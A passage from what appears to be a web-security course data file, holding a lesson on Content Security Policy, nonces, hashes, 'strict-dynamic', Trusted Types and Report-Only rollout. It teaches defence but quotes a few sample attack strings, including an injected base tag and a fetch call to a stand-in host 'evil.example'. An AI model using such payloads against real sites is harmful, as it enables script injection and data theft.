  <span class="lc-body"><span class="lc-title">Khoá học liên quan: Next.js — The React Framework</span><span class="lc-sub">Đọc thêm (tuỳ chọn) về Server Components, Client Components và cách hiển thị nội dung người dùng sạch sẽ trong Next.js.</span></span>
</a>
</div>
`,
    },
    {
      title: "2.4 — Content Security Policy|||2.4 — Content Security Policy",
      slug: "sec-2-4-csp",
      type: "LESSON",
      isFreePreview: true,
      description: "Hiểu tận gốc Content Security Policy như lớp phòng thủ thứ hai chống XSS: Strict CSP bằng Nonce, Hash và strict-dynamic, Trusted Types, chế độ Report-Only và chiến lược triển khai dần không làm sập web.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 2 · Lesson 2.4 · Cross-site scripting (XSS)</span>
<h2>Content Security Policy is the seatbelt that still holds when an XSS bug slips past your first line of defence</h2>
<p class="lead">Across <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1</a>, <a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Lesson 2.2</a>, and <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Lesson 2.3</a>, you built the primary wall against XSS: context-aware output encoding, safe React/Next.js rendering, and allowlist HTML sanitisation. Yet in real production systems, one missed <code>dangerouslySetInnerHTML</code>, one outdated sanitiser, or one misconfigured upload endpoint can still let malicious markup reach a browser. <strong>Content Security Policy (CSP)</strong> is your browser-enforced second line of defence (mitigating <strong>CWE-79</strong> under <strong>A05:2025 Injection</strong>, previously <strong>A03:2021 Injection</strong>, while missing or broken CSP sits under <strong>A02:2025 Security Misconfiguration</strong>, previously <strong>A05:2021</strong>). In this lesson, you will learn how CSP works from zero, why host allowlists fail, how to build <strong>Strict CSP</strong> with <strong>nonces</strong>, <strong>hashes</strong>, and <code>'strict-dynamic'</code>, how <strong>Trusted Types</strong> locks down DOM XSS sinks, and how to roll out CSP safely using <strong>Report-Only</strong> mode without breaking live users.</p>

<div class="callout warn"><strong>Ethical rule first:</strong> every attack simulation, CSP bypass check, and test script in this lesson runs strictly inside local Node.js scripts on your own machine (or on your own local server bound to <code>127.0.0.1</code>). Never probe or inject payloads against school systems, classmates&#39; projects, or any third-party site without explicit written permission.</div>

<h3>1. What is CSP? The seatbelt that still holds when XSS slips past your first line</h3>
<p>Picture a university lab building where every official notice must be approved before being pinned to the corridor board. Output encoding and HTML sanitisation are the front-desk staff checking papers before they go up. <strong>Content Security Policy (CSP)</strong> is a completely separate rule given directly to the security guard inside the room (the user&#39;s web browser): <em>"Even if an unapproved paper somehow ends up on the board, DO NOT execute any instruction on it unless it carries today&#39;s unique cryptographic stamp from the lab office — and never send any equipment outside this building."</em></p>
<p>Technically, CSP is an HTTP response header (<code>Content-Security-Policy</code>) sent by your server (Express, Next.js, Spring Boot, or nginx) alongside every HTML page. The browser parses this policy and strictly enforces which scripts may execute, which <strong>origins</strong> (defined as <code>scheme + host + port</code>, e.g. <code>https://app.example.com:443</code> — changing the protocol, domain, or port makes it a different origin) may supply styles, images, fonts, or frames, and which external URLs JavaScript may contact via <code>fetch</code>, <code>XMLHttpRequest</code>, or <code>WebSocket</code>.</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Layer 1 · Encode</span><span class="lz-v">Context-aware output encoding &amp; React auto-escaping (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1</a>, <a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Lesson 2.2</a>) stop untrusted text from ever becoming HTML or URLs.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 2 · Sanitise</span><span class="lz-v">HTML5 parser + strict allowlist (DOMPurify / <code>sanitize-html</code>, <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Lesson 2.3</a>) strips dangerous markup when rich text or Markdown is required.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 3 · Strict CSP</span><span class="lz-v">HTTP response header instructing the browser to run <strong>only</strong> scripts carrying a fresh per-request <code>nonce</code> or exact <code>sha256</code> hash — neutralising injected inline scripts, event handlers, and untrusted external scripts.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 4 · Trusted Types + HttpOnly</span><span class="lz-v"><code>require-trusted-types-for 'script'</code> blocks raw strings entering dangerous DOM sinks, while <code>HttpOnly</code> cookies (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Lesson 4.2</a>) limit credential theft if anything still runs.</span></div>
</div>

<h4>Core CSP directives you must know</h4>
<p>A CSP header is a semicolon-separated (<code>;</code>) list of <strong>directives</strong>. Inside each directive, allowed sources are separated by spaces:</p>

<table>
  <thead>
    <tr>
      <th>Directive</th>
      <th>What it controls</th>
      <th>Recommended starting point</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>default-src</code></td>
      <td>Fallback rule for <em>fetch</em> directives (<code>script-src</code>, <code>style-src</code>, <code>img-src</code>, <code>font-src</code>, <code>connect-src</code>, <code>object-src</code>, <code>frame-src</code>, etc.) when omitted.</td>
      <td><code>default-src 'self'</code> (or <code>'none'</code> for ultra-strict APIs/pages).</td>
    </tr>
    <tr>
      <td><code>script-src</code></td>
      <td>Where JavaScript may load from and whether inline scripts or <code>eval()</code> may execute. CSP Level 3 also splits fine-grained <code>script-src-elem</code> (tags) and <code>script-src-attr</code> (inline <code>onclick</code> handlers).</td>
      <td><code>script-src 'nonce-...' 'strict-dynamic'</code> (or <code>'sha256-...'</code> for static pages).</td>
    </tr>
    <tr>
      <td><code>object-src</code></td>
      <td>Legacy plugin embeds (<code>&lt;object&gt;</code>, <code>&lt;embed&gt;</code>, <code>&lt;applet&gt;</code>) that attackers can abuse to bypass script rules.</td>
      <td><code>object-src 'none'</code> (always explicit!).</td>
    </tr>
    <tr>
      <td><code>base-uri</code></td>
      <td>Allowed URLs in <code>&lt;base href="..."&gt;</code>. <strong>Does NOT fall back to <code>default-src</code>!</strong></td>
      <td><code>base-uri 'none'</code> (or <code>'self'</code>).</td>
    </tr>
    <tr>
      <td><code>connect-src</code></td>
      <td>Allowed destinations for <code>fetch()</code>, <code>XMLHttpRequest</code>, <code>WebSocket</code>, <code>EventSource</code>, and <code>navigator.sendBeacon()</code>.</td>
      <td><code>connect-src 'self'</code> plus only exact API/WebSocket origins you own.</td>
    </tr>
    <tr>
      <td><code>img-src</code>, <code>style-src</code>, <code>font-src</code></td>
      <td>Allowed origins for images, CSS stylesheets, and web fonts.</td>
      <td><code>img-src 'self' data: https://media.yourapp.com</code>; <code>style-src 'self' 'nonce-...'</code> (see inline-style note below); avoid <code>*</code>.</td>
    </tr>
    <tr>
      <td><code>form-action</code></td>
      <td>Allowed target URLs for <code>&lt;form action="..."&gt;</code> submissions. <strong>Does NOT fall back to <code>default-src</code>!</strong></td>
      <td><code>form-action 'self'</code> (add payment gateway origins only if forms POST directly there).</td>
    </tr>
    <tr>
      <td><code>frame-ancestors</code></td>
      <td>Which origins may embed your page inside an <code>&lt;iframe&gt;</code> (anti-clickjacking, supersedes <code>X-Frame-Options</code> — covered in depth in <a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">Lesson 5.3</a>). <strong>Does NOT fall back to <code>default-src</code>!</strong></td>
      <td><code>frame-ancestors 'none'</code> (or <code>'self'</code>).</td>
    </tr>
    <tr>
      <td><code>upgrade-insecure-requests</code></td>
      <td>Instructs the browser to automatically upgrade plain <code>http://</code> subresource links on the page to <code>https://</code>.</td>
      <td>Include on HTTPS production sites (other transport headers like HSTS are covered in <a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">Lesson 5.4</a>).</td>
    </tr>
  </tbody>
</table>

<p><strong>Practical note on <code>style-src</code> and inline styles:</strong> React <code>style={{ ... }}</code> props, Next.js, and many UI or CSS-in-JS libraries generate inline <code>&lt;style&gt;</code> tags or inline <code>style</code> attributes, so copying <code>style-src 'self'</code> verbatim often breaks page layouts and tempts beginners to blindly paste in <code>'unsafe-inline'</code>. While <code>style-src</code> carries lower risk than <code>script-src</code>, its risk is <strong>not zero</strong> (injected CSS can still spoof UI elements or exfiltrate sensitive attribute values via CSS selectors). The clean fix is attaching your per-request <code>'nonce-...'</code> to <code>&lt;style&gt;</code> tags (and moving inline attributes into CSS classes/modules); allowing <code>'unsafe-inline'</code> in <code>style-src</code> should only be a temporary pragmatic step <em>after</em> <code>script-src</code> is tightly locked down — and never in <code>script-src</code>.</p>

<h4>Four CSP syntax rules that trip up beginners</h4>
<ol>
  <li><strong>Keywords require single quotes; hosts and schemes do not:</strong> write <code>'self'</code>, <code>'none'</code>, <code>'strict-dynamic'</code>, <code>'nonce-...'</code>, <code>'sha256-...'</code> WITH single quotes. If you write <code>default-src self</code> without quotes, the browser treats <code>self</code> as a literal hostname (<code>https://self</code>) and blocks your own site! Conversely, schemes like <code>https:</code>, <code>data:</code> and domains like <code>https://media.example.com</code> have <strong>no</strong> quotes.</li>
  <li><strong><code>default-src</code> does NOT cover everything:</strong> non-fetch directives — specifically <code>base-uri</code>, <code>form-action</code>, <code>frame-ancestors</code>, and <code>sandbox</code> — never inherit from <code>default-src</code>. Always declare <code>base-uri 'none'</code> and <code>frame-ancestors 'none'</code> (or <code>'self'</code>) explicitly.</li>
  <li><strong>Always send CSP via HTTP headers, not <code>&lt;meta&gt;</code> tags:</strong> an HTML <code>&lt;meta http-equiv="Content-Security-Policy"&gt;</code> tag cannot enforce <code>frame-ancestors</code>, <code>report-uri</code>, <code>report-to</code>, or <code>sandbox</code>, cannot run in <code>Report-Only</code> mode, and only applies to markup parsed <em>after</em> the tag appears.</li>
  <li><strong>Multiple CSP headers are intersected, never overridden:</strong> if nginx sends one <code>Content-Security-Policy</code> header and Express sends another, the browser requires every resource to satisfy <strong>both</strong> policies. Adding a second CSP header can only make rules stricter, never looser — and if the same directive appears twice inside one header, the browser keeps only the <strong>first</strong> occurrence and ignores the duplicate.</li>
</ol>

<div class="pitfall co-tieu-de"><p><strong>Trap — Adding <code>'unsafe-inline'</code> (or <code>'unsafe-eval'</code>) to silence a console error, or forgetting quotes around <code>'self'</code>.</strong> The moment you write <code>script-src 'self' 'unsafe-inline'</code> without a nonce or hash, any attacker who injects <code>&lt;script&gt;...&lt;/script&gt;</code> or <code>&lt;img src=x onerror="..."&gt;</code> runs arbitrary JavaScript — your CSP has been gutted for XSS protection! Likewise, <code>'unsafe-eval'</code> allows <code>eval()</code>, <code>new Function()</code>, and string-based <code>setTimeout("...")</code>, reopening DOM XSS paths. Never use standalone <code>'unsafe-inline'</code> or <code>'unsafe-eval'</code> in production <code>script-src</code>.</p></div>

<h3>2. Why host-allowlist CSP fails — and how Strict CSP wins with Nonces, Hashes, and 'strict-dynamic'</h3>
<p>When teams first try CSP, almost everyone writes a <strong>host allowlist</strong> policy like this:</p>
<p><code>script-src 'self' https://cdn.jsdelivr.net https://ajax.googleapis.com https://www.googletagmanager.com</code></p>
<p><strong>What if an attacker finds an XSS injection on your page under that policy?</strong> They cannot write inline <code>&lt;script&gt;alert(1)&lt;/script&gt;</code>, so it <em>looks</em> safe — until you realise what lives on those allowed domains:</p>
<ul>
  <li><strong>JSONP endpoints:</strong> many third-party APIs and legacy endpoints accept a <code>?callback=</code> query parameter that reflects attacker-supplied JavaScript straight into an executable script response from an <em>allowed</em> domain (for example <code>&lt;script src="https://allowed-cdn.example/jsonp?callback=stealSession"&gt;</code>).</li>
  <li><strong>Script gadgets on public CDNs:</strong> a <em>script gadget</em> is a benign piece of code inside an existing library that reads plain HTML attributes (such as AngularJS 1.x&#39;s <code>ng-app</code> / <code>ng-click</code>) and evaluates expressions from them. Because public CDNs like <code>cdnjs</code>, <code>jsdelivr</code>, or <code>googleapis</code> host older library versions containing such gadgets, an attacker can turn ordinary HTML injection into arbitrary JavaScript execution without a single inline <code>&lt;script&gt;</code> tag.</li>
  <li><strong>Your own <code>'self'</code> origin:</strong> remember that an <strong>origin</strong> is the exact tuple <code>scheme + host + port</code> (e.g. <code>https://labflow.local:443</code>). If your site allows file uploads served from the same origin or has a single JSONP endpoint, even <code>'self'</code> can be turned against you.</li>
</ul>
<p>In a landmark ACM CCS 2016 study (<em>"CSP Is Dead, Long Live CSP!"</em> by Lukas Weichselbaum and colleagues at Google), researchers analysed real-world CSP deployments across the web and showed that the vast majority of host-allowlist policies could be bypassed via JSONP endpoints or hosted library gadgets on whitelisted domains. That research led to the modern standard recommended by Google, OWASP, and W3C: <strong>Strict CSP</strong> based on cryptographic <strong>nonces</strong> or <strong>hashes</strong> combined with <code>'strict-dynamic'</code>.</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-2-4-csp-a1.webp" alt="Illustration of Nonce-based Strict Content Security Policy: the server generates a fresh unique key badge per response and stamps it onto legitimate scripts, allowing them through the browser checkpoint while blocking injected attacker scripts that lack the matching badge."></p>
<p><em>Above:</em> how Nonce-based Strict CSP works. On every single HTTP response, the server mints a fresh cryptographic nonce and stamps it onto both the <code>Content-Security-Policy</code> header and every legitimate <code>&lt;script nonce="..."&gt;</code> tag. Any script injected by an attacker lacks the matching seal and is blocked at the browser checkpoint.</p>

<h4>Option A: Nonce-based Strict CSP (best for dynamic SSR apps like Express, Next.js dynamic routes, Spring Boot)</h4>
<p>A <strong>nonce</strong> ("number used once") is a random, unpredictable token generated freshly on the server for <strong>every single HTTP response</strong> using a cryptographically secure random generator (at least <strong>128 bits / 16 bytes</strong> encoded in Base64, e.g. <code>crypto.randomBytes(16).toString('base64')</code>). Follow its 4-step lifecycle:</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Generate fresh 128-bit nonce</span><span class="lz-d">Your Express/Next.js/Spring middleware generates a brand-new random Base64 token on each incoming HTML request (never <code>Math.random()</code>, never reused).</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Attach to CSP response header</span><span class="lz-d">Server sets <code>Content-Security-Policy: script-src 'nonce-abc123...' 'strict-dynamic'; object-src 'none'; base-uri 'none'</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Stamp legitimate script tags</span><span class="lz-d">The HTML template adds <code>nonce="abc123..."</code> only to your own trusted <code>&lt;script&gt;</code> tags — never to user-controlled content.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Browser verifies before running</span><span class="lz-d">Browser runs scripts with the exact matching nonce (and child scripts they create under <code>'strict-dynamic'</code>). Any injected <code>&lt;script&gt;</code> or <code>onerror=</code> lacks the unguessable nonce and is blocked.</span></div>
</div>

<p><strong>Crucial subtlety about <code>'unsafe-inline'</code> alongside a nonce:</strong> in CSP Level 2+ browsers, the presence of a valid <code>'nonce-...'</code> or <code>'sha256-...'</code> in <code>script-src</code> causes the browser to <strong>automatically ignore</strong> <code>'unsafe-inline'</code>. That is why you sometimes see Google&#39;s backwards-compatible Strict CSP recipe written as <code>script-src 'nonce-...' 'strict-dynamic' https: 'unsafe-inline'</code>: modern CSP3 browsers ignore both <code>https:</code> and <code>'unsafe-inline'</code> (enforcing only the nonce and <code>'strict-dynamic'</code>), while ancient browsers fall back gracefully instead of breaking. For modern web apps where legacy browser support is unnecessary, omitting <code>'unsafe-inline'</code> completely keeps your header cleaner and easier to audit in CI.</p>

<h4>Option B: Hash-based Strict CSP (best for static HTML pages, SSG, or CDN/nginx-cached pages)</h4>
<p><strong>What if your page is statically generated at build time (Next.js SSG, Astro, documentation sites) and cached by Cloudflare or nginx for thousands of visitors?</strong> You <em>cannot</em> put a per-request nonce inside a cached HTML file — because every visitor would receive the exact same nonce, letting an attacker read the nonce from their own visit and plant it in a Stored XSS payload!</p>
<p>For static pages, use a <strong>hash</strong> instead: compute the SHA-256 (or SHA-384 / SHA-512) digest of the <strong>exact UTF-8 bytes</strong> inside an inline <code>&lt;script&gt;...&lt;/script&gt;</code> block, Base64-encode it, and place <code>'sha256-&lt;base64&gt;'</code> in <code>script-src</code>. Even adding a single extra space or newline changes the hash completely, so any attacker-modified script fails verification immediately. (Note: inline event handlers like <code>&lt;button onclick="save()"&gt;</code> are NOT unlocked by plain hashes unless you also add <code>'unsafe-hashes'</code> — the cleaner, safer fix is always removing inline event attributes and attaching listeners with <code>addEventListener</code> in your script.)</p>
<p><strong>How CSP and Subresource Integrity (SRI) complement each other:</strong> CSP hashes/nonces authorise <em>which</em> scripts may run, whereas <strong>SRI</strong> (<code>&lt;script src="https://cdn.example/lib.js" integrity="sha384-..." crossorigin="anonymous"&gt;</code>) verifies that the bytes fetched from a third-party CDN have not been tampered with. CSP alone cannot detect when an already-trusted script file is silently modified on its host — so on sensitive pages (such as checkout or login), always pair CSP with SRI or self-host and control the script directly.</p>

<h4>How <code>'strict-dynamic'</code> solves third-party scripts — and its #1 surprise</h4>
<p>Real web apps load trusted scripts (analytics, payment widgets, chat boxes) that dynamically inject helper <code>&lt;script&gt;</code> tags via <code>document.createElement('script')</code>. Without <code>'strict-dynamic'</code>, those dynamically created scripts do not carry your nonce and get blocked unless you allowlist every single CDN domain they touch. Adding <code>'strict-dynamic'</code> tells CSP Level 3 browsers to distinguish two ways a script enters the page:</p>
<ul>
  <li><strong>Parser-inserted script (requires a nonce or hash):</strong> a <code>&lt;script src="/static/app.js" nonce="..."&gt;</code> tag written directly in the original HTML document that the browser&#39;s HTML parser discovers as it reads the page.</li>
  <li><strong>Non-parser-inserted / dynamically created script (inherits trust):</strong> a script created at runtime via DOM APIs such as <code>const s = document.createElement('script'); s.src = '...'; document.head.appendChild(s);</code> called by a script that was <em>already verified</em> by a nonce or hash — under <code>'strict-dynamic'</code>, it automatically inherits trust without needing its own nonce or a domain allowlist entry.</li>
</ul>
<p><strong>The #1 surprise that breaks apps during rollout:</strong> once <code>'strict-dynamic'</code> is present in <code>script-src</code>, modern browsers <strong>ignore host allowlists AND <code>'self'</code></strong>! Even your own <code>&lt;script src="/static/app.js"&gt;</code> will be <strong>blocked</strong> unless that tag ALSO carries <code>nonce="..."</code> (or is loaded dynamically by a nonced bootstrap script). You will watch this exact behaviour happen live in Demo 2 below.</p>

<table>
  <thead>
    <tr>
      <th>CSP Strategy</th>
      <th>How scripts are trusted</th>
      <th>Works with CDN / static HTML caching?</th>
      <th>Resistance to CDN JSONP / gadget bypass</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Host Allowlist</strong> (<code>script-src 'self' https://cdn...</code>)</td>
      <td>By domain/origin URL</td>
      <td>Yes</td>
      <td><strong>Weak</strong> — any JSONP or old library on an allowed host bypasses CSP</td>
    </tr>
    <tr>
      <td><strong>Nonce-based Strict CSP</strong> (<code>'nonce-...' 'strict-dynamic'</code>)</td>
      <td>Unique 128-bit random token per HTTP response</td>
      <td><strong>No</strong> — HTML must be rendered dynamically per request (<code>Cache-Control: no-store</code> / private)</td>
      <td><strong>Strong</strong> — untrusted hosts and injected tags are ignored completely</td>
    </tr>
    <tr>
      <td><strong>Hash-based Strict CSP</strong> (<code>'sha256-...' 'strict-dynamic'</code>)</td>
      <td>Exact cryptographic digest of script bytes</td>
      <td><strong>Yes</strong> — ideal for SSG, docs, and nginx-served static builds</td>
      <td><strong>Strong</strong> — requires build step to update header when script changes</td>
    </tr>
  </tbody>
</table>

<div class="pitfall co-tieu-de"><p><strong>Trap — Reusing/caching nonces, omitting <code>base-uri 'none'</code>, or forgetting <code>nonce</code> on your own scripts under <code>'strict-dynamic'</code>.</strong> Three classic Strict CSP bugs: (1) generating a nonce once at server startup or letting nginx/Cloudflare cache an HTML page containing a nonce makes the nonce predictable and useless; (2) setting <code>default-src 'self'; script-src 'nonce-...' 'strict-dynamic'</code> WITHOUT <code>base-uri 'none'</code> lets an attacker inject <code>&lt;base href=&quot;https://evil.example/&quot;&gt;</code>, redirecting your own relative <code>&lt;script src="/app.js" nonce="..."&gt;</code> (which STILL has the valid nonce!) to load <code>https://evil.example/app.js</code>; (3) enabling <code>'strict-dynamic'</code> without adding <code>nonce</code> to every parser-inserted <code>&lt;script src="/static/..."&gt;</code> immediately breaks your own bundles.</p></div>

<h3>3. Trusted Types + CSP: locking down dangerous DOM XSS sinks</h3>
<p>In <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1</a> and <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Lesson 2.3</a>, we previewed <strong>Trusted Types</strong>. Why do we need it if we already have Strict CSP? Strict CSP blocks injected inline <code>&lt;script&gt;</code> tags and <code>onerror</code> attributes — but it does not stop your own already-trusted (nonced) JavaScript from accidentally writing raw user input into dangerous DOM sinks like <code>element.innerHTML</code>, <code>document.write()</code>, or <code>script.src</code> (for instance, assigning a malicious script URL or injecting phishing HTML into the page).</p>
<p>By adding two directives to your CSP header, the browser refuses to accept raw JavaScript strings in dangerous DOM injection sinks and immediately throws a <code>TypeError</code> unless the value was created by an explicitly registered policy. When pairing Trusted Types with DOMPurify, <strong>pick ONE of these two approaches</strong> (and make sure the policy name in your <code>trusted-types</code> header matches the approach you choose):</p>
<ul>
  <li><strong>Option 1 — Custom wrapper policy (shown in the code below):</strong> put <code>require-trusted-types-for 'script'; trusted-types dompurify-policy dompurify;</code> in your CSP header, register <code>window.trustedTypes.createPolicy('dompurify-policy', ...)</code>, and pass <code>{ RETURN_TRUSTED_TYPE: false }</code> inside <code>createHTML</code> so DOMPurify returns a sanitised string that your custom policy wraps into a <code>TrustedHTML</code> object. (Keep <code>dompurify</code> in the list too: DOMPurify parses input internally via <code>DOMParser</code>, itself a Trusted Types sink, using its own built-in <code>dompurify</code> policy — without it, sanitising fails under enforcement.)</li>
  <li><strong>Option 2 — DOMPurify&#39;s built-in policy (shorter, no manual <code>createPolicy</code>):</strong> your CSP header <strong>must instead</strong> list <code>require-trusted-types-for 'script'; trusted-types dompurify;</code> (DOMPurify&#39;s built-in policy name). Then call <code>container.innerHTML = DOMPurify.sanitize(dirtyHtml, { RETURN_TRUSTED_TYPE: true })</code> directly to get a <code>TrustedHTML</code> object.</li>
</ul>

<pre><code class="language-javascript"><span class="tok-comment">// Illustrative browser module: Option 1 (custom wrapper policy 'dompurify-policy')</span>
<span class="tok-comment">// Header required: require-trusted-types-for 'script'; trusted-types dompurify-policy dompurify;</span>
<span class="tok-comment">// (does not run in Node.js here; pairs with Lesson 2.3 sanitisation)</span>
import DOMPurify from 'dompurify';

let htmlPolicy = null;
if (typeof window !== 'undefined' &amp;&amp; window.trustedTypes) {
  htmlPolicy = window.trustedTypes.createPolicy('dompurify-policy', {
    <span class="tok-comment">// RETURN_TRUSTED_TYPE: false returns a plain sanitised string for our wrapper policy to box as TrustedHTML</span>
    createHTML: (dirty) =&gt; DOMPurify.sanitize(dirty, { RETURN_TRUSTED_TYPE: false }),
  });
}

export function renderRichHtml(container, dirtyHtml) {
  if (htmlPolicy) {
    <span class="tok-comment">// Returns a TrustedHTML object accepted by innerHTML under require-trusted-types-for 'script'</span>
    container.innerHTML = htmlPolicy.createHTML(dirtyHtml);
  } else {
    <span class="tok-comment">// Fallback for browsers without native Trusted Types support</span>
    container.innerHTML = DOMPurify.sanitize(dirtyHtml);
  }
}

<span class="tok-comment">// Alternative Option 2 (header MUST instead declare: trusted-types dompurify;):</span>
<span class="tok-comment">// container.innerHTML = DOMPurify.sanitize(dirtyHtml, { RETURN_TRUSTED_TYPE: true });</span>

<span class="tok-comment">// Any accidental raw write anywhere else in your codebase now throws a TypeError:</span>
<span class="tok-comment">// container.innerHTML = userBio; // -&gt; TypeError: This document requires 'TrustedHTML' assignment.</span></code></pre>

<p><em>Honest note on browser support:</em> Trusted Types has been supported in Chromium browsers (Chrome, Edge) for years and is standardised by W3C with expanding support across other browser engines. Always pair it with feature detection (<code>if (window.trustedTypes)</code>) and keep DOMPurify / output encoding active underneath — Trusted Types is an extra guardrail that turns silent DOM XSS bugs into loud, catchable runtime errors during development and testing.</p>

<h3>4. Report-Only mode and a phased rollout strategy that will not break production</h3>
<p><strong>What if you turn on a strict <code>Content-Security-Policy</code> header straight onto your live SWP391 project or VPS production site without testing first?</strong> Everything looks fine on your homepage — until users complain that the checkout button stopped working, Google Fonts disappeared, avatars from Cloudflare R2 went blank, or a Next.js hydration script got silently blocked!</p>
<p>That is why CSP ships with a dedicated dry-run header: <strong><code>Content-Security-Policy-Report-Only</code></strong>. When the browser receives this header, it evaluates every resource against your candidate policy, prints red warnings in DevTools Console, and POSTs a JSON violation report to your collector endpoint — <strong>without blocking a single resource for real users</strong>.</p>
<p>Even better: a server can send <strong>BOTH</strong> headers at the same time during upgrades — a working baseline inside <code>Content-Security-Policy</code> (enforced) plus your next, stricter policy inside <code>Content-Security-Policy-Report-Only</code> (observed)!</p>

<h4>Two violation reporting formats: <code>report-uri</code> vs <code>report-to</code> + <code>Reporting-Endpoints</code></h4>
<ul>
  <li><strong><code>report-uri /api/csp-report</code> (CSP Level 2 — legacy, still widely supported):</strong> marked deprecated in CSP Level 3, yet still supported across major browsers. Sends HTTP POST with <code>Content-Type: application/csp-report</code> and a JSON body shaped like <code>{ "csp-report": { "document-uri", "effective-directive", "blocked-uri", "disposition", ... } }</code>.</li>
  <li><strong><code>report-to csp-endpoint</code> + <code>Reporting-Endpoints: csp-endpoint="https://yourapp.com/api/csp-report"</code> (Reporting API v1 / CSP Level 3 — modern standard):</strong> sends batched JSON arrays with <code>Content-Type: application/reports+json</code> shaped like <code>[{ "type": "csp-violation", "url", "body": { "effectiveDirective", "blockedURL", "disposition", "sample" } }]</code>. (Note: the modern <code>Reporting-Endpoints</code> header supersedes the older JSON-formatted <code>Report-To</code> header.)</li>
  <li><strong><code>'report-sample'</code> keyword:</strong> adding <code>'report-sample'</code> inside <code>script-src</code> tells the browser to include the first 40 characters of a blocked inline script or handler in the violation report, making it dramatically easier to tell whether a violation came from your own legacy button (<code>bookRoom(301)</code>) or a real XSS payload (<code>fetch("https://evil.example/...")</code>).</li>
</ul>

<p><strong>Practical best practice:</strong> include <strong>both</strong> <code>report-uri /api/csp-report</code> and <code>report-to csp-endpoint</code> (with <code>Reporting-Endpoints</code>) for full cross-browser coverage, and <strong>harden the collector endpoint itself</strong>: enforce a strict body size cap (e.g. 8–16 KB), rate limit per IP, redact sensitive query parameters like <code>?token=...</code> from <code>document-uri</code> before logging (see <a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">Lesson 9.1</a>), and filter out noisy browser-extension reports (<code>chrome-extension://</code>, <code>moz-extension://</code>, <code>safari-extension://</code>) that belong to users&#39; local add-ons rather than your app.</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-2-4-csp-a2.webp" alt="Two-stage diagram of phased Content Security Policy rollout: Stage 1 uses Report-Only mode to observe traffic and collect anomaly telemetry without breaking users, and Stage 2 switches to Enforcement mode to block injected scripts while alerting engineers."></p>
<p><em>Above:</em> the safe two-stage rollout pattern. First, <code>Report-Only</code> observes live traffic and collects violation telemetry without interrupting users while engineers filter out browser extension noise and fix legitimate app code. Once actionable app violations drop to zero, switching to enforced <code>Content-Security-Policy</code> blocks attacks and fires security alerts.</p>

<h4>The 5-phase gradual rollout playbook for an existing app</h4>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Phase 1</span><span class="lz-t">Audit &amp; remove inline code</span><span class="lz-d">Inventory all scripts, styles, fonts, media domains (e.g. R2/S3), and API endpoints. Refactor inline <code>onclick="..."</code> handlers to <code>addEventListener</code> and eliminate <code>eval()</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Phase 2</span><span class="lz-t">Ship Report-Only + collector</span><span class="lz-d">Deploy your target policy in <code>Content-Security-Policy-Report-Only</code> with <code>/api/csp-report</code>. Collect data in staging, then production for 1–2 weeks.</span></div>
  <div class="lz-step"><span class="lz-k">Phase 3</span><span class="lz-t">Triage noise vs real bugs</span><span class="lz-d">Filter browser extensions (<code>chrome-extension://</code>), fix remaining legitimate violations, and check whether third-party browser API calls should move behind a backend proxy.</span></div>
  <div class="lz-step"><span class="lz-k">Phase 4</span><span class="lz-t">Enforce baseline + tighten</span><span class="lz-d">Switch verified baseline (at minimum <code>object-src 'none'</code>, <code>base-uri 'none'</code>, <code>frame-ancestors 'none'</code>) to enforced <code>Content-Security-Policy</code>, then test Strict Nonce/Hash in parallel <code>Report-Only</code> before enforcing it.</span></div>
  <div class="lz-step"><span class="lz-k">Phase 5</span><span class="lz-t">Monitor spikes &amp; lock in CI</span><span class="lz-d">Alert on sudden violation spikes (early warning of active XSS or broken release) and add CI tests so future PRs cannot accidentally add <code>'unsafe-inline'</code> or drop <code>base-uri</code>.</span></div>
</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — Setting CSP in BOTH nginx and Express/Next.js, or forgetting nginx&#39;s <code>add_header</code> inheritance trap.</strong> Two VPS headaches that hit self-hosted deployments constantly: (1) if nginx sets a static <code>Content-Security-Policy: script-src 'self'</code> AND Express sets a dynamic nonce CSP, the browser enforces the <strong>intersection</strong> of both headers — blocking any dynamically loaded scripts or nonced inline scripts that nginx&#39;s static header forbids! Pick <strong>one</strong> authoritative owner per route (Express/Next.js for dynamic HTML with nonces; nginx for static sites). (2) In nginx, placing <em>any</em> <code>add_header</code> directive inside a <code>location { ... }</code> block (such as <code>Cache-Control</code>) silently <strong>wipes out</strong> every <code>add_header</code> inherited from the parent <code>server { ... }</code> block — so your CSP header quietly disappears on those routes! Always verify headers with <code>curl -I</code> across every route.</p></div>

<h3>5. Run it yourself step by step on Node.js (no npm packages needed)</h3>
<p>Time to see every CSP rule in action with zero magic. We will run four self-contained Node.js scripts (Node 22+, zero <code>npm install</code>) inside <code>chay/sec-2-4-csp/</code>. Quick syntax primer for the built-in JS features used below:</p>
<ul>
